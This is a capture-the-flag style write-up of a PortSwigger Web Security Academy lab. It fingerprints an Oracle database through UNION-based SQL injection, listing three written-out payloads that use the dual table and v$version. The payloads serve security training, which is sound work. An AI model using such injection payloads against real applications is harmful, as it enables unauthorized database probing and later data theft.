# 🧪 Lab: SQL injection attack, querying the database type and version on Oracle

* **Platform:** PortSwigger Web Security Academy
* **Difficulty:** Practitioner
* **Target Goal:** Identify the database as Oracle and display its version string using a `UNION` attack.

---

### 🎯 Vulnerability Analysis

In Oracle databases, every `SELECT` statement requires a `FROM` clause. When running a `UNION SELECT` payload without querying a real table, we can use Oracle's built-in `dual` dummy table so the syntax stays valid.

Once we confirm the column count and string compatibility using `FROM dual`, we can query `BANNER` from `v$version` to read the Oracle database type and version.

---

### Proof of Concept (PoC) & Exploitation Steps

1. Intercepted the category filter request in **Burp Suite** (or edited the `category` parameter in the URL).
2. Found that the query returns **2 columns** using Oracle's `dual` table:
```
'+UNION+SELECT+NULL,NULL+FROM+dual--
```

3. Checked string support on both columns with:
```
'+UNION+SELECT+'abc','abc'+FROM+dual--
```
4. Queried the Oracle version from v$version using the first column:
```
'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
``` 
5. Confirmed that the Oracle database version details appeared on the page and the lab was solved.

---

### Proof of Completion

![Lab Solved](../assets/lab-07-sqli-oracle-version.png)
